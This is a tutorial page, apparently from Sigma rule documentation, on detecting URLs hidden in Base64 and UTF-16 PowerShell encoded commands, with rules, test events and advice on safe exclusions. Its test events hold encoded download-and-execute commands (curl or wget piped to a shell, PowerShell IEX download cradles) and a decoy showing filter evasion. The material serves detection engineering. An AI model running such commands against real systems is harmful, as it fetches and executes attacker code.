---
icon: hunt
title: Find payloads hidden in Base64
description: Attackers encode commands so that plain string matches miss them. Sigma's encoding modifiers search the encoded text directly, and the rule stays readable while the query grows.
badges: ["base64offset", "wide", "filters"]
---

Attackers rarely type a download URL in plain text on a command line. They encode the command in Base64 first, because the encoded string contains no `http://` for a detection to find and it survives quoting in shells, scheduled tasks and registry values. A rule that looks for URLs in command lines therefore misses the very commands it was written for.

Decoding every command line at search time is expensive, and most SIEMs cannot do it inside a detection. The practical alternative is to search for the encoded form of the string you care about. This page shows how that works, why one string has three encoded forms, how PowerShell changes the picture, and how to exclude local traffic without giving attackers a way around the rule.

## Search for the encoded form

The rule below looks for `http://` and `https://` inside Base64 on Linux command lines. It catches a common pattern in which a script is decoded and piped straight into a shell, so the URL never appears in plain text.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

All three encoded commands match, even though they share no common substring that a person could spot. The last one decodes to `uptime`, which contains no URL, so the rule ignores it. Look at the converted query: one line in the rule became six wildcard patterns, and the next section explains why.

## Why one string has three encodings

Base64 reads its input three bytes at a time and writes four characters for each group. The characters that represent `http://` therefore depend on where the string starts within a group, and that depends on how many bytes come before it. The same seven bytes can produce three completely different strings.

| Bytes before `http://` | Example command | What `http://` becomes |
| --- | --- | --- |
| A multiple of 3 | `http://203.0.113.7/z` | `aHR0cDovL` |
| One more than a multiple of 3 | `wget -qO- https://...` (10 bytes) | `h0dHA6Ly`, or `h0dHBzOi8v` for https |
| Two more than a multiple of 3 | `curl -s http://...` (8 bytes) | `odHRwOi8v` |

The first and last characters of each form also change with the neighbouring bytes, so they cannot be part of the search. The `base64offset` modifier generates all three forms and trims those unstable edges, which leaves the fragments you see in the query. Writing them by hand is possible, but it is easy to get one wrong or to forget an offset, and the mistake never shows up as an error. The rule simply misses a third of the attacks.

> [!TIP] Use `base64` only for values that start the encoded text
> The plain `base64` modifier encodes the value once, at offset zero. That is right when the value is always at the start of the encoded text, such as a fixed header, and wrong for a URL that could appear anywhere in a script. Use `base64offset` with `contains` for anything in the middle.

## PowerShell encodes UTF-16 first

PowerShell's `-EncodedCommand` switch takes Base64, but of the command in UTF-16LE rather than ASCII. Every character becomes two bytes, with a zero byte after each ASCII letter, so the Base64 of `http://` looks different again. The `wide` modifier converts the value to UTF-16LE before `base64offset` encodes it, and the two modifiers together cover every offset of the PowerShell form.

The first version of this rule also tries to exclude local health checks. A monitoring agent on these hosts calls `http://127.0.0.1` every few minutes with an encoded command, and the team wants those calls out of the alert queue.

```sigma live targets="splunk,kusto@microsoft_xdr,esql@ecs_windows" focus="14-18"
title: Encoded PowerShell fetches a URL
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  filter_local:
    CommandLine|wide|base64offset|contains:
      - 'http://localhost'
      - 'http://127.0.0.1'
  condition: all of selection_* and not filter_local
level: high
```
```json events
[
  {"_expect": true, "_note": "download cradle", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "https download", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "health check", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "localhost decoy", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```

The rule catches both downloads and ignores the health check, but the last test fails. That command first requests `http://127.0.0.1/` and then downloads and runs a script from an external address. Because it contains a local URL, `filter_local` removes it, and the real download goes unreported.

## Exclude local traffic without opening a hole

The problem with `filter_local` is that it trusts text the attacker writes. Anyone who reads the rule, or guesses at it, can add a harmless local request to their command and walk past the detection. Exclusions are safer when they depend on something the attacker does not control, such as the parent process, the user or the signer.

The fixed rule only excludes local URLs when the monitoring agent is the parent. A command that contains `http://127.0.0.1` but comes from `cmd.exe` is still reported.

```sigma live targets="splunk,kusto@microsoft_xdr,esql@ecs_windows" focus="14-17"
title: Encoded PowerShell fetches a URL
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  filter_health_check:
    ParentImage: 'C:\Program Files\Contoso\Monitor\monitor-agent.exe'
    CommandLine|wide|base64offset|contains: 'http://127.0.0.1'
  condition: all of selection_* and not filter_health_check
level: high
```
```json events
[
  {"_expect": true, "_note": "download cradle", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "https download", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "health check", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "localhost decoy", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```

All five events now behave as expected. The decoy still contains a local URL, but it comes from `cmd.exe`, so the filter does not apply. An attacker who wanted the exclusion would have to run their command as the monitoring agent, which is a much higher bar than adding a few characters.

> [!WARNING] Filters on content are a promise to the attacker
> Every exclusion tells an attacker what to include to stay hidden. Before you filter on a command line, a URL or a file name, ask whether the attacker can write that value. If they can, pair it with a condition they cannot easily change.

## Why this rule belongs in Sigma

The final rule is 18 lines of YAML, and every line says what it means. The queries it becomes are a different matter. The table shows the length of the converted query on each platform.

| Platform | Query length | Encoded fragments |
| --- | --- | --- |
| Splunk SPL | 542 characters | 9 |
| Microsoft Defender KQL | 761 characters | 9 |
| Elastic ES\|QL | 792 characters | 9 |
| Elastic EQL | 563 characters | 9 |
| SQLite | 791 characters | 9 |

Nobody can review the SPL version by reading it. A change to the exclusion shows up in a pull request as one encoded fragment replacing another, and a reviewer has no way to tell `http://127.0.0.1` from `http://127.0.0.2` without decoding it. In the Sigma rule the same change is a readable diff on a single line.

```diff [rule.yml]
   filter_health_check:
     ParentImage: 'C:\Program Files\Contoso\Monitor\monitor-agent.exe'
-    CommandLine|wide|base64offset|contains: 'http://127.0.0.1'
+    CommandLine|wide|base64offset|contains: 'http://127.0.0.1:8080/health'
```

Storing the rule in Sigma also keeps the encoding correct. The modifiers generate every offset for every value, so a new URL in the list cannot be added with two of its three forms. The same file converts for each SIEM you run, and the test events above travel with it, so a change that breaks the decoy case fails in review rather than in production.

## Other encodings worth knowing

| Modifier | What it handles | Typical use |
| --- | --- | --- |
| `base64offset` | Base64 at any alignment | Encoded scripts, `-EncodedCommand`, `FromBase64String` arguments |
| `wide` | UTF-16LE, before any other encoding | PowerShell, Windows registry values, .NET strings |
| `utf16be`, `utf16` | Big-endian UTF-16, or UTF-16 with a byte-order mark | Less common payloads and files |
| `windash` | `-`, `/` and the Unicode dash characters | Switches such as `-enc` and `/enc` |
| `re` | A regular expression | Patterns that encoding modifiers cannot express |

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [PowerShell: about_PowerShell_exe and -EncodedCommand](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_powershell_exe)
- [ATT&CK T1027: Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [ATT&CK T1059.001: PowerShell](https://attack.mitre.org/techniques/T1059/001/)
